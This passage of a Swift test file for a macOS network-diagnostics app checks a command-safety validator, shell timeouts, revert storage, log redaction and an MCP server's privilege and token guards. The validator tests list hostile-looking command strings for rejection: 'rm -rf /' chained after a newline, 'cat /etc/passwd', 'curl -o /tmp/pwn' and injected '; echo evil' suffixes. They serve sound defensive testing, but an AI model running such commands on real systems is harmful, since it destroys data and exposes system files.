        #expect(escaped.contains("\\\"DNS\\\""))
    }
}

// MARK: - Suite 8: Comprehensive Hardening & Regression Tests (9 Required Groups)
@Suite("Hardening & Regression Suite")
struct HardeningRegressionTests {

    private func makeSnapshot(ip: String, ssid: String? = nil, transport: ActiveTransport = .wifi) -> HealthSnapshot {
        var s = HealthSnapshot()
        s.transport = transport
        s.ip = ip
        s.router = "192.168.1.1"
        s.internetPing = PingStats(sent: 3, received: 3, minMs: 18, avgMs: 20, maxMs: 22, stddevMs: 1)
        s.dnsSystemMs = 10
        s.resolver = ResolverContext(systemDNSLatencyMs: 10)
        s.webReachable = true
        s.captivePortal = false
        if let ssid {
            var w = WiFiLink()
            w.powerOn = true
            w.ssid = ssid
            w.rssi = -45
            w.noise = -92
            s.wifi = w
        }
        HealthGrader.grade(&s)
        return s
    }

    // Group 1: DiagnosticPipeline.evaluate() never deadlocks when called concurrently with applyFix, runPeriodicHeartbeat, or scanNearbyNetworks
    @Test("1. DiagnosticPipeline.evaluate never deadlocks under concurrent heartbeat, scanNearbyNetworks, and applyFix")
    func testPipelineConcurrentEvaluateNeverDeadlocks() async {
        let pipeline = DiagnosticPipeline()
        let snap1 = makeSnapshot(ip: "192.168.1.10", ssid: "NetOne")
        let snap2 = makeSnapshot(ip: "192.168.1.20", ssid: "NetTwo")
        let echoFix = CatalogFix(
            id: "test_echo_fix",
            title: "Echo",
            category: .general,
            summary: "Echo",
            expectedImpact: "None",
            command: "echo ok",
            needsAdmin: false,
            privilegeLevel: PrivilegeLevel.none,
            kind: .refresh
        )

        let completed: Bool? = await withDeadline(5.0) {
            async let hb = pipeline.runPeriodicHeartbeat(overrideSnapshot: snap1)
            async let scan = pipeline.scanNearbyNetworks(currentSnapshot: snap1, overrideCandidates: [])
            async let fixOutcome = pipeline.applyFix(echoFix, snapshot: snap1, runPostFixLiveCheck: false)
            async let evalA = pipeline.evaluate(snapshot: snap1, trigger: "test_a", runLiveProbes: false)
            async let evalB = pipeline.evaluate(snapshot: snap2, trigger: "test_b", runLiveProbes: false)

            let (_, _, fRes, rA, rB) = await (hb, scan, fixOutcome, evalA, evalB)
            return fRes.commandResult.succeeded && rA.snapshot.ip == "192.168.1.10" && rB.snapshot.ip == "192.168.1.20"
        }
        #expect(completed == true, "Concurrent evaluate() must never deadlock and must preserve distinct explicit snapshots")
    }

    // Group 2: OptimizationCatalog.isSafePlaybookCommand rejects bypasses & CatalogFix JSON round-trip preserves 2.3.0 fields
    @Test("2. OptimizationCatalog rejects root/metacharacter bypasses and preserves schema 2.3.0 fields on JSON round-trip")
    func testCatalogSecurityBypassesAndRoundTrip() throws {
        #expect(OptimizationCatalog.isSafePlaybookCommand("lpstat -p | awk '{print}'; echo evil") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("printf 'add state:/network/interface/en0/RefreshConfiguration temporary\\n' | scutil; echo evil") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("echo ok\nrm -rf /") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("echo ok || whoami") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("sleep 10 &") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("cat <(whoami)") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("route -n flush") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("curl -o /tmp/pwn https://www.apple.com") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("cat /etc/hosts /etc/passwd") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("ifconfig en0 down") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("pfctl -d") == false)
        #expect(OptimizationCatalog.isSafePlaybookCommand("cat /etc/hosts") == true)
        #expect(OptimizationCatalog.isSafePlaybookCommand("ifconfig en0") == true)
        #expect(OptimizationCatalog.isSafePlaybookCommand("ifconfig awdl0 down") == true)
        #expect(OptimizationCatalog.isSafePlaybookCommand("pfctl -s info") == true)
        #expect(OptimizationCatalog.isSafePlaybookCommand("curl -sI -m 4 https://www.apple.com") == true)
        #expect(OptimizationCatalog.isSafePlaybookCommand("printf 'add State:/Network/Interface/en0/RefreshConfiguration temporary\\n' | scutil") == true)

        // Reject unsupported schemaVersion even though CustomOptimizationLibrary exists
        let badSchemaURL = FileManager.default.temporaryDirectory
            .appendingPathComponent("netpilot-bad-schema-\(UUID().uuidString).json")
        defer { try? FileManager.default.removeItem(at: badSchemaURL) }
        let badJSON = #"{"schemaVersion":"9.0.0","generatedAt":"2026-11-29","model":"future","diagnosedEnvironment":"macOS","fixes":[{"id":"safe_one","title":"S","summary":"S","expectedImpact":"S","command":"dscacheutil -flushcache"}]}"#
        try badJSON.data(using: .utf8)!.write(to: badSchemaURL)
        #expect(OptimizationCatalog.shared.loadFixes(from: badSchemaURL).isEmpty)

        var original = CatalogFix(
            id: "roundtrip_test",
            title: "Roundtrip",
            category: .tcp,
            summary: "Test",
            expectedImpact: "Test",
            command: "networkQuality -v",
            needsAdmin: false,
            privilegeLevel: PrivilegeLevel.none,
            kind: .diagnostic
        )
        original.timeoutSeconds = 45
        original.revertCapture = "mtu"
        original.catalogSupportedTransports = ["wifi", "ethernet"]

        let data = try JSONEncoder().encode(original)
        let decoded = try JSONDecoder().decode(CatalogFix.self, from: data)
        #expect(decoded.timeoutSeconds == 45)
        #expect(decoded.revertCapture == "mtu")
        #expect(decoded.catalogSupportedTransports == ["wifi", "ethernet"])
    }

    // Group 3: Shell.run terminates background grandchild processes on timeout without zombies and captures >150 KB stdout
    @Test("3. Shell.run kills background grandchildren on timeout, handles early EOF, and captures >150 KB stdout")
    func testShellGrandchildKillAndLargeOutput() async {
        let res = await Shell.run("/bin/zsh", ["-c", "sleep 30 & echo \"CHILD_PID=$!\"; sleep 30"], timeout: 0.4)
        #expect(res.status == -2)
        if let line = res.output.split(separator: "\n").first(where: { $0.hasPrefix("CHILD_PID=") }),
           let childPID = pid_t(line.dropFirst("CHILD_PID=".count).trimmingCharacters(in: .whitespacesAndNewlines)),
           childPID > 0 {
            try? await Task.sleep(nanoseconds: 250_000_000)
            #expect(Darwin.kill(childPID, 0) != 0, "Background grandchild PID \(childPID) must be terminated with process group")
        } else {
            Issue.record("Failed to capture CHILD_PID from Shell.run output: \(res.output)")
        }

        // Child that closes stdout/stderr early while continuing to run must still time out cleanly without deadlocking ioQueue
        let earlyEOF = await Shell.run("/bin/zsh", ["-c", "exec >&- 2>&-; sleep 5"], timeout: 0.35)
        #expect(earlyEOF.status == -2)
        #expect(earlyEOF.durationMs < 1500)

        let big = await Shell.run("/bin/zsh", ["-c", "printf 'X%.0s' {1..160000}"], timeout: 5.0)
        #expect(big.status == 0)
        #expect(big.output.count >= 160_000)
    }

    // Group 4: CommandExecutor honors declarative allowExitCodes: [0, 1] on a real exit-code-1 command
    @Test("4. CommandExecutor honors declarative allowExitCodes [0, 1] without ; echo masking")
    func testCommandExecutorAllowExitCodes() async {
        let fix = CatalogFix(
            id: "test_exit1",
            title: "Test Exit 1",
            category: .diagnostics,
            summary: "Checks pgrep exit 1",
            expectedImpact: "Non-fatal",
            command: "pgrep -x netpilot_nonexistent_proc_xyz_999",
            needsAdmin: false,
            privilegeLevel: PrivilegeLevel.none,
            kind: .diagnostic,
            allowExitCodes: [0, 1]
        )
        let res = await CommandExecutor.execute(fix, asProbe: true)
        #expect(res.exitCode == 1)
        #expect(res.succeeded == true)
    }

    // Group 5: NetworkProbes.detectPathMTUDetails distinguishes normal reduced MTU from an actual blackhole
    @Test("5. NetworkProbes.evaluatePathMTUResults distinguishes healthy reduced MTU from a TLS blackhole")
    func testPathMTUReducedVsBlackhole() async {
        let healthyReduced = await NetworkProbes.evaluatePathMTUResults(
            baselinePingOK: true,
            fullDF1472OK: false,
            clampedDF1352OK: true,
            tlsHandshakeOK: { true }
        )
        #expect(healthyReduced.reduced == true)
        #expect(healthyReduced.blackhole == false)

        let actualBlackhole = await NetworkProbes.evaluatePathMTUResults(
            baselinePingOK: true,
            fullDF1472OK: false,
            clampedDF1352OK: true,
            tlsHandshakeOK: { false }
        )
        #expect(actualBlackhole.reduced == true)
        #expect(actualBlackhole.blackhole == true)
    }

    // Group 6: RevertStateStore preserves original pre-NetPilot baseline on repeat applies, keys by (fixID, serviceName), and captures/restores proxy + WPAD
    @Test("6. RevertStateStore preserves original baseline, keys by (fixID, serviceName), and restores proxy + WPAD")
    func testRevertStateStoreBaselineAndProxy() async {
        let tempURL = FileManager.default.temporaryDirectory
            .appendingPathComponent("netpilot-revert-hardening-\(UUID().uuidString).json")
        defer { try? FileManager.default.removeItem(at: tempURL) }

        let store = RevertStateStore(storageURL: tempURL)
        let originalWiFi = RevertSnapshot(fixID: "dns_set_resolver", serviceName: "Wi-Fi", interfaceName: "en0", previousDNSServers: ["9.9.9.9"])
        let secondWiFi = RevertSnapshot(fixID: "dns_set_resolver", serviceName: "Wi-Fi", interfaceName: "en0", previousDNSServers: ["1.1.1.1"])
        let originalEth = RevertSnapshot(fixID: "dns_set_resolver", serviceName: "Ethernet", interfaceName: "en5", previousDNSServers: [])

        await store.record(originalWiFi)
        await store.record(secondWiFi) // Must NOT overwrite original pre-NetPilot baseline
        await store.record(originalEth) // Separate service key

        let fetchedWiFi = await store.snapshot(for: "dns_set_resolver", serviceName: "Wi-Fi")
        let fetchedEth = await store.snapshot(for: "dns_set_resolver", serviceName: "Ethernet")
        let fetchedMissingService = await store.snapshot(for: "dns_set_resolver", serviceName: "Thunderbolt Ethernet")
        #expect(fetchedWiFi?.previousDNSServers == ["9.9.9.9"])
        #expect(fetchedEth?.previousDNSServers == [])
        #expect(fetchedMissingService == nil, "Must never leak another service's snapshot")

        // PostFixEvaluator with hasCapturedRevert: true and revertCommand == nil must return verdict == "revert" on regression
        let fixNoStaticRevert = CatalogFix(
            id: "dns_set_resolver",
            title: "Set DNS",
            category: .dns,
            summary: "DNS",
            expectedImpact: "DNS",
            command: "networksetup -setdnsservers {active_service} 1.1.1.1",
            revertCommand: nil
        )
        let beforeSnap = makeSnapshot(ip: "192.168.1.42", ssid: "HomeNet")
        var regressedSnap = beforeSnap
        regressedSnap.dnsSystemMs = 350
        regressedSnap.grade = .poor
        let ver = await PostFixEvaluator.evaluate(
            fix: fixNoStaticRevert,
            hasCapturedRevert: true,
            before: beforeSnap,
            after: regressedSnap,
            deltas: MetricDelta.compare(beforeSnap, regressedSnap),
            allowAFMOnDivergence: false
        )
        #expect(ver.verdict == "revert")

        let proxySnap = RevertSnapshot(
            fixID: "proxy_disable_all",
            serviceName: "Wi-Fi",
            interfaceName: "en0",
            previousProxyState: CapturedProxyState(
                webEnabled: true,
                webServer: "127.0.0.1",
                webPort: 8888,
                pacEnabled: true,
                pacURL: "http://proxy.corp.local/proxy.pac",
                autoDiscoveryEnabled: true
            )
        )
        let restoreCmd = proxySnap.restorationCommand() ?? ""
        #expect(restoreCmd.contains("networksetup -setwebproxy 'Wi-Fi' '127.0.0.1' 8888"))
        #expect(restoreCmd.contains("networksetup -setwebproxystate 'Wi-Fi' on"))
        #expect(restoreCmd.contains("networksetup -setautoproxyurl 'Wi-Fi' 'http://proxy.corp.local/proxy.pac'"))
        #expect(restoreCmd.contains("networksetup -setproxyautodiscovery 'Wi-Fi' on"))
    }

    // Group 7: NetworkDossierReport.redactText redacts 1-digit arp -a MACs, public IPs, and SSIDs; NetPilotLogger redacts ssid and IP/MAC in cmd/out
    @Test("7. NetworkDossierReport and NetPilotLogger redact 1-digit arp MACs, public IPs, and SSIDs")
    func testDossierAndLoggerRedaction() {
        let raw = "arp: ? (203.0.113.42) at 0:a0:bc:dc:e7:e0 on en0; SSID: SecretCorpWiFi; DNS: 1.1.1.1"
        let redacted = NetworkDossierReport.redactText(raw, ssidToScrub: "SecretCorpWiFi")
        #expect(!redacted.contains("0:a0:bc:dc:e7:e0"))
        #expect(!redacted.contains("203.0.113.42"))
        #expect(!redacted.contains("SecretCorpWiFi"))
        #expect(redacted.contains("xx:xx:xx:xx:xx:xx"))
        #expect(redacted.contains("[REDACTED-IP]"))
        #expect(redacted.contains("[REDACTED-SSID]"))
        #expect(redacted.contains("1.1.1.1"))

        let logFields = NetPilotLogger.redactFields([
            LogField("ssid", "SecretCorpWiFi"),
            LogField("cmd", "networksetup -setairportnetwork en0 SecretCorpWiFi"),
            LogField("out", "192.168.1.42 at 0:a0:bc:dc:e7:e0"),
        ], enabled: true)
        let byKey = Dictionary(uniqueKeysWithValues: logFields.map { ($0.key, $0.value) })
        #expect(byKey["ssid"] == "<redacted-ssid>")
        #expect(byKey["cmd"]?.contains("SecretCorpWiFi") == false)
        #expect(byKey["out"]?.contains("192.168.1.42") == false)
        #expect(byKey["out"]?.contains("0:a0:bc:dc:e7:e0") == false)
    }

    // Group 8: AFMAdvisor.relevantFixesForQuestion does not match "packet" to .proxy or "skip" to .dhcp
    @Test("8. AFMAdvisor.relevantFixesForQuestion uses word boundaries so 'packet' and 'skip' do not misfire")
    func testRelevantFixesWordBoundaries() throws {
        let catalog = OptimizationCatalog.shared.loadFixes(from: testResourceURL("optimization_library", ext: "json"))
        let packetFixes = AFMAdvisor.relevantFixesForQuestion("Why is there packet loss?", catalog: catalog, limit: 6)
        #expect(!packetFixes.contains { $0.categoryEnum == .proxy }, "'packet' must not trigger .proxy via 'pac'")

        let skipFixes = AFMAdvisor.relevantFixesForQuestion("Should I skip this check?", catalog: catalog, limit: 6)
        #expect(!skipFixes.contains { $0.categoryEnum == .dhcp }, "'skip' must not trigger .dhcp via 'ip'")
    }

    // Group 9: AutoNetworkAdvisor deterministic ranking and dual-band deduplication keep the best band/RSSI
    @Test("9. AutoNetworkAdvisor deterministic ranking & dual-band deduplication keep strongest band/RSSI")
    func testAutoNetworkAdvisorRankingAndDedup() async {
        let candidates = [
            NetworkScanCandidate(ssid: "HomeMesh", bssid: "aa:bb:cc:00:00:01", rssi: -68, channel: 6, band: "2.4 GHz", isKnownProfile: true, securityType: "WPA2 Personal"),
            NetworkScanCandidate(ssid: "HomeMesh", bssid: "aa:bb:cc:00:00:02", rssi: -52, channel: 149, band: "5 GHz", isKnownProfile: true, securityType: "WPA3 Personal"),
            NetworkScanCandidate(ssid: "HomeMesh", bssid: "aa:bb:cc:00:00:03", rssi: -60, channel: 149, band: "5 GHz", isKnownProfile: true, securityType: "WPA3 Personal"),
            NetworkScanCandidate(ssid: "CoffeeShopOpen", bssid: "11:22:33:44:55:66", rssi: -45, channel: 36, band: "5 GHz", isKnownProfile: false, securityType: "Open"),
        ]
        let deduped = AutoNetworkAdvisor.deduplicateAndRank(candidates)
        #expect(deduped.count == 3, "Same (ssid, band) keeps strongest BSSID while preserving 2.4 GHz vs 5 GHz bands")
        #expect(deduped.first?.ssid == "HomeMesh")
        #expect(deduped.first?.band == "5 GHz")
        #expect(deduped.first?.bssid == "aa:bb:cc:00:00:02")

        var current = makeSnapshot(ip: "192.168.1.42", ssid: "HomeMesh", transport: .wifi)
        current.wifi?.band = "2.4 GHz"
        current.wifi?.rssi = -72
        let plan = await AutoNetworkAdvisor.decideLogicalOrder(current: current, candidates: candidates)
        #expect(plan.source == .rules)
        #expect(plan.prioritizedSSIDs.first == "HomeMesh")
    }
}

// MARK: - Suite 9: Bounded MCP Server & Session Guard Tests
@Suite("Bounded MCP Server & Session Guard Tests")
struct BoundedMCPServerTests {

    private func makeWiredDegradedEvaluation() -> PipelineEvaluation {
        var s = HealthSnapshot()
        s.transport = .wiredEthernet
        s.interface = "en5"
        s.serviceName = "Ethernet"
        s.ip = "192.168.1.50"
        s.router = "192.168.1.1"
        s.internetPing = PingStats(sent: 5, received: 5, minMs: 15, avgMs: 18, maxMs: 22, stddevMs: 2)
        s.dnsSystemMs = 220.0
        s.dnsCloudflareMs = 15.0
        s.resolver = ResolverContext(systemDNSLatencyMs: 220.0)
        s.webReachable = true
        s.captivePortal = false
        s.activeTarget = ActiveNetworkTarget(
            bsdDevice: "en5",
            serviceName: "Ethernet",
            serviceID: "SVC-ETH-5",
            physicalTransport: .ethernet
        )
        HealthGrader.grade(&s)

        let catalog = OptimizationCatalog.shared.loadFixes(from: testResourceURL("optimization_library", ext: "json"))
        let signals = FaultClassifier.classify(s)
        let ev = ParsedEvidence(cloudflareDNSMs: 15.0, googleDNSMs: 22.0)
        let eligible = FixEligibilityEngine.eligibleFixes(from: catalog, snapshot: s, signals: signals, evidence: ev)
        return PipelineEvaluation(
            runID: "rmcp01",
            snapshot: s,
            signals: signals,
            evidence: ev,
            eligibleFixes: eligible,
            assessment: Assessment(verdict: s.headline, fixes: [], source: .rules, latencyMs: 1),
            trace: [],
            isHealthyFastPath: false,
            totalMs: 1
        )
    }

    @Test("1. Eligibility enforcement rejects ineligible fixes and pruned option IDs")
    func testEligibilityEnforcement() async throws {
        let eval = makeWiredDegradedEvaluation()
        let guardActor = MCPSessionGuard(policy: MCPServerPolicy(maxPrivilege: .root))
        let diagToken = await guardActor.mintDiagnosisToken(evaluation: eval)

        await #expect(throws: MCPGuardError.fixNotEligible("wifi_soft_bounce")) {
            _ = try await guardActor.planFix(diagnosisToken: diagToken, fixID: "wifi_soft_bounce")
        }

        // dns_set_resolver is eligible, but "dhcp" is pruned when customDNS is empty and no captive portal
        await #expect(throws: MCPGuardError.optionNotEligible(fixID: "dns_set_resolver", optionID: "dhcp")) {
            _ = try await guardActor.planFix(diagnosisToken: diagToken, fixID: "dns_set_resolver", optionID: "dhcp")
        }
    }

    @Test("2. Privilege ceiling enforces maxPrivilege (.none vs .admin_conditional)")
    func testPrivilegeCeiling() async throws {
        let eval = makeWiredDegradedEvaluation()

        let noneGuard = MCPSessionGuard(policy: MCPServerPolicy(maxPrivilege: .none))
        let noneDiag = await noneGuard.mintDiagnosisToken(evaluation: eval)
        await #expect(throws: MCPGuardError.privilegeExceeded(fixID: "dns_set_resolver", required: .admin_conditional, maxAllowed: .none)) {
            _ = try await noneGuard.planFix(diagnosisToken: noneDiag, fixID: "dns_set_resolver", optionID: "cloudflare")
        }

        let adminGuard = MCPSessionGuard(policy: MCPServerPolicy(maxPrivilege: .admin_conditional))
        let adminDiag = await adminGuard.mintDiagnosisToken(evaluation: eval)
        let planned = try await adminGuard.planFix(diagnosisToken: adminDiag, fixID: "dns_set_resolver", optionID: "cloudflare")
        #expect(planned.fix.id == "dns_set_resolver")
        await #expect(throws: MCPGuardError.privilegeExceeded(fixID: "dns_flush_cache", required: .root, maxAllowed: .admin_conditional)) {
            _ = try await adminGuard.planFix(diagnosisToken: adminDiag, fixID: "dns_flush_cache")
        }
    }

    @Test("3. Single-use and TTL token enforcement")
    func testSingleUseAndTTL() async throws {
        let eval = makeWiredDegradedEvaluation()
        let guardActor = MCPSessionGuard(policy: MCPServerPolicy(maxPrivilege: .admin_conditional, planTTLSeconds: 60))
        let diagToken = await guardActor.mintDiagnosisToken(evaluation: eval)
        let planned = try await guardActor.planFix(diagnosisToken: diagToken, fixID: "dns_set_resolver", optionID: "cloudflare")

        let dummyOutcome = FixExecutionOutcome(
            runID: "r1",
            commandResult: CommandExecutionResult(exitCode: 0, output: "OK", durationMs: 5, succeeded: true),
            beforeSnapshot: eval.snapshot,
            afterSnapshot: eval.snapshot,
            deltas: [],
            verification: PostFixVerificationResult(verdict: "keep", summary: "OK", deltaSummary: "none", isAFM: false),
            revertSnapshot: nil
        )

        let outcome = try await guardActor.applyPlannedFix(
            planToken: planned.planToken,
            liveTargetProvider: { eval.snapshot.activeTarget },
            revertCaptureProvider: { _, _, _ in RevertSnapshot(fixID: "dns_set_resolver", serviceName: "Ethernet", interfaceName: "en5", previousDNSServers: []) },
            executor: { _ in dummyOutcome }
        )
        #expect(outcome.commandResult.succeeded == true)

        // Reusing the same plan_token must fail immediately
        await #expect(throws: MCPGuardError.invalidOrExpiredToken(planned.planToken)) {
            _ = try await guardActor.applyPlannedFix(
                planToken: planned.planToken,
                liveTargetProvider: { eval.snapshot.activeTarget },
                executor: { _ in dummyOutcome }
            )
        }

        // Expired token fails
        let expiredPlan = try await guardActor.planFix(diagnosisToken: diagToken, fixID: "dns_set_resolver", optionID: "cloudflare")
        await #expect(throws: MCPGuardError.invalidOrExpiredToken(expiredPlan.planToken)) {
            _ = try await guardActor.applyPlannedFix(
                planToken: expiredPlan.planToken,
                now: Date().addingTimeInterval(120),
                liveTargetProvider: { eval.snapshot.activeTarget },
                executor: { _ in dummyOutcome }
            )
        }
    }

    @Test("4. Interface drift detection aborts applyPlannedFix")
    func testInterfaceDriftDetection() async throws {
        let eval = makeWiredDegradedEvaluation()
        let guardActor = MCPSessionGuard(policy: MCPServerPolicy(maxPrivilege: .admin_conditional))
        let diagToken = await guardActor.mintDiagnosisToken(evaluation: eval)
        let planned = try await guardActor.planFix(diagnosisToken: diagToken, fixID: "dns_set_resolver", optionID: "cloudflare")

        let driftedTarget = ActiveNetworkTarget(
            bsdDevice: "en0",
            serviceName: "Wi-Fi",
            serviceID: "SVC-WIFI-0",
            physicalTransport: .wifi
        )

        await #expect(throws: MCPGuardError.transportDrifted(
            expected: "Ethernet (en5, ethernet)",
            actual: "Wi-Fi (en0, wifi)"
        )) {
            _ = try await guardActor.applyPlannedFix(
                planToken: planned.planToken,
                liveTargetProvider: { driftedTarget },
                executor: { _ in
                    Issue.record("Executor must not be called when transport drifted")
                    fatalError("unreachable")
                }
            )
        }
    }

    @Test("5. Fail-closed revert capture aborts when capture returns nil")
    func testFailClosedRevertCapture() async throws {
        let eval = makeWiredDegradedEvaluation()
        let guardActor = MCPSessionGuard(policy: MCPServerPolicy(maxPrivilege: .admin_conditional))
        let diagToken = await guardActor.mintDiagnosisToken(evaluation: eval)
        let planned = try await guardActor.planFix(diagnosisToken: diagToken, fixID: "dns_set_resolver", optionID: "cloudflare")

        await #expect(throws: MCPGuardError.revertCaptureRequiredButUnavailable("dns_set_resolver")) {
            _ = try await guardActor.applyPlannedFix(
                planToken: planned.planToken,
                liveTargetProvider: { eval.snapshot.activeTarget },
                revertCaptureProvider: { _, _, _ in nil },
                executor: { _ in
                    Issue.record("Executor must not be called when revert capture fails")
                    fatalError("unreachable")
                }
            )
        }
    }

    @Test("6. Probe safety gate allows read-only none probes and rejects actionable/root entries")
    func testProbeSafetyGate() async throws {
        let guardActor = MCPSessionGuard(policy: MCPServerPolicy(maxPrivilege: .none))
        let probe = try await guardActor.validateProbe(probeID: "dns_check_scutil")
        #expect(probe.id == "dns_check_scutil")

        await #expect(throws: MCPGuardError.probeNotAllowed("dns_set_resolver")) {
            _ = try await guardActor.validateProbe(probeID: "dns_set_resolver")
        }
        await #expect(throws: MCPGuardError.probeNotAllowed("firewall_check_pf")) {
            _ = try await guardActor.validateProbe(probeID: "firewall_check_pf")
        }
    }

    @Test("7. Default redaction and JSON-RPC routing (initialize, tools/list, resources/list, resources/read)")
    func testJSONRPCRoutingAndRedaction() async throws {
        let router = MCPServerRouter(policy: MCPServerPolicy(maxPrivilege: .none, redactOutput: true))

        let initResp = await router.handleLine(#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05"}}"#) ?? ""
        #expect(initResp.contains(#""name":"netpilot-mcp""#))
        #expect(initResp.contains(#""version":"4.0.0""#))

        let toolsResp = await router.handleLine(#"{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}"#) ?? ""
        for tool in ["netpilot_status", "netpilot_diagnose", "netpilot_run_probe", "netpilot_plan_fix", "netpilot_apply_fix", "netpilot_revert_fix"] {
            #expect(toolsResp.contains(tool))
        }

        let resListResp = await router.handleLine(#"{"jsonrpc":"2.0","id":3,"method":"resources/list","params":{}}"#) ?? ""
        for uri in ["netpilot://catalog/summary", "netpilot://revert/pending", "netpilot://logs/recent"] {
            #expect(resListResp.contains(uri))
        }

        let catalogReadResp = await router.handleLine(#"{"jsonrpc":"2.0","id":4,"method":"resources/read","params":{"uri":"netpilot://catalog/summary"}}"#) ?? ""
        #expect(!catalogReadResp.contains("dscacheutil -flushcache"), "Catalog summary must not expose raw shell command strings")

        var snap = HealthSnapshot()
        snap.ip = "192.168.1.42"
        snap.router = "192.168.1.1"
        var w = WiFiLink()
        w.ssid = "SecretCorpWiFi"
        w.bssid = "aa:bb:cc:dd:ee:ff"
        snap.wifi = w
        let dto = MCPRedactor.snapshotDTO(snap, redact: true)
        let dtoData = try JSONSerialization.data(withJSONObject: dto)
        let dtoText = String(decoding: dtoData, as: UTF8.self)
        #expect(!dtoText.contains("SecretCorpWiFi"))
        #expect(!dtoText.contains("192.168.1.42"))
        #expect(!dtoText.contains("aa:bb:cc:dd:ee:ff"))
    }

    @Test("8. v4.0.0 version, iface_set_priority revertCommand == nil, and enableLocalAFM: false")
    func testV4VersionAndDeterministicEvaluate() async {
        #expect(NetPilotCore.version() == "4.0.0")
        let catalog = OptimizationCatalog.shared.loadFixes(from: testResourceURL("optimization_library", ext: "json"))
        let ifacePriority = catalog.first(where: { $0.id == "iface_set_priority" })
        #expect(ifacePriority != nil)
        #expect(ifacePriority?.revertCommand == nil)

        var degraded = HealthSnapshot()
        degraded.transport = .wiredEthernet
        degraded.interface = "en5"
        degraded.serviceName = "Ethernet"
        degraded.ip = "192.168.1.50"
        degraded.router = "192.168.1.1"
        degraded.internetPing = PingStats(sent: 5, received: 5, minMs: 10, avgMs: 12, maxMs: 15, stddevMs: 1)
        degraded.dnsSystemMs = 250
        degraded.resolver = ResolverContext(systemDNSLatencyMs: 250)
        degraded.webReachable = true
        HealthGrader.grade(&degraded)

        let pipeline = DiagnosticPipeline()
        let eval = await pipeline.evaluate(snapshot: degraded, trigger: "mcp_test", runLiveProbes: false, enableLocalAFM: false)
        #expect(eval.assessment.source == .rules)
        #expect(eval.trace.contains { $0.source == "Deterministic (MCP)" })
    }

    @Test("9. Offline drift aborts applyPlannedFix when liveTargetProvider returns nil")
    func testOfflineDriftAbortsApply() async throws {
        let eval = makeWiredDegradedEvaluation()
        let guardActor = MCPSessionGuard(policy: MCPServerPolicy(maxPrivilege: .admin_conditional))
        let diagToken = await guardActor.mintDiagnosisToken(evaluation: eval)
        let planned = try await guardActor.planFix(diagnosisToken: diagToken, fixID: "dns_set_resolver", optionID: "cloudflare")

        await #expect(throws: MCPGuardError.transportDrifted(
            expected: "Ethernet (en5, ethernet)",
            actual: "none (offline)"
        )) {
            _ = try await guardActor.applyPlannedFix(
                planToken: planned.planToken,
                liveTargetProvider: { nil },
                executor: { _ in
                    Issue.record("Executor must not be called when liveTargetProvider returns nil")
                    fatalError("unreachable")
                }
            )
        }
    }

    @Test("10. Cross-service revertFix passes saved serviceName and interfaceName to executor")
    func testCrossServiceRevertFix() async throws {
        let guardActor = MCPSessionGuard(policy: MCPServerPolicy(maxPrivilege: .admin_conditional))

        var wifiSnap = HealthSnapshot()
        wifiSnap.transport = .wifi
        wifiSnap.serviceName = "Wi-Fi"
        wifiSnap.interface = "en0"
        wifiSnap.ip = "192.168.1.42"

        let savedEth = RevertSnapshot(
            fixID: "dns_set_resolver",
            serviceName: "Ethernet",
            interfaceName: "en5",
            previousDNSServers: ["9.9.9.9"]
        )

        let outcome = try await guardActor.revertFix(
            fixID: "dns_set_resolver",
            serviceName: "Ethernet",
            snapshotProvider: { [wifiSnap] in wifiSnap },
            revertLookup: { id, svc in
                #expect(id == "dns_set_resolver")
                #expect(svc == "Ethernet")
                return savedEth
            },
            executor: { fix, targetSnap in
                #expect(fix.id == "dns_set_resolver")
                #expect(targetSnap.serviceName == "Ethernet")
                #expect(targetSnap.interface == "en5")
                return FixExecutionOutcome(
                    runID: "r-rev",
                    commandResult: CommandExecutionResult(exitCode: 0, output: "Reverted", durationMs: 5, succeeded: true),
                    beforeSnapshot: targetSnap,
                    afterSnapshot: targetSnap,
                    deltas: [],
                    verification: PostFixVerificationResult(verdict: "keep", summary: "Reverted", deltaSummary: "none", isAFM: false),
                    revertSnapshot: savedEth
                )
            }
        )
        #expect(outcome.commandResult.succeeded == true)
    }

    @Test("11. initialize negotiates 2025-03-26 for newer clients while honoring 2024-11-05")
    func testInitializeProtocolNegotiation() async {
        let router = MCPServerRouter(policy: MCPServerPolicy())
        let respNew = await router.handleLine(#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18"}}"#) ?? ""
        #expect(respNew.contains(#""protocolVersion":"2025-03-26""#))

        let respOld = await router.handleLine(#"{"jsonrpc":"2.0","id":2,"method":"initialize","params":{"protocolVersion":"2024-11-05"}}"#) ?? ""
        #expect(respOld.contains(#""protocolVersion":"2024-11-05""#))
    }
}

@Suite("DNS & Guest Gateway Regression Tests")
struct DNSAndGuestGatewayRegressionTests {
    @Test("1. Guest Wi-Fi dropping gateway ICMP but passing internetPing emits zero gatewayUnreachable and grades .good")
    func testGuestWiFiGatewayICMPDropIsGood() {
        var snap = HealthSnapshot()
        snap.transport = .wifi
        snap.interface = "en0"
        snap.serviceName = "Wi-Fi"
        snap.ip = "192.168.1.50"
        snap.gatewayPing = PingStats(sent: 3, received: 0, minMs: nil, avgMs: nil, maxMs: nil, stddevMs: nil)
        snap.internetPing = PingStats(sent: 5, received: 5, minMs: 12.0, avgMs: 14.0, maxMs: 16.0, stddevMs: 1.5)
        snap.dnsSystemMs = 12.0
        snap.resolver.systemDNSLatencyMs = 12.0
        snap.webReachable = true

        HealthGrader.grade(&snap)
        #expect(snap.grade == .good)

        let signals = FaultClassifier.classify(snap)
        #expect(!signals.contains(.gatewayUnreachable))
    }

    @Test("2. Unreachable gateway AND unreachable internetPing still emits .gatewayUnreachable")
    func testTrueGatewayOutageEmitsGatewayUnreachable() {
        var snap = HealthSnapshot()
        snap.transport = .wifi
        snap.interface = "en0"
        snap.serviceName = "Wi-Fi"
        snap.ip = "192.168.1.50"
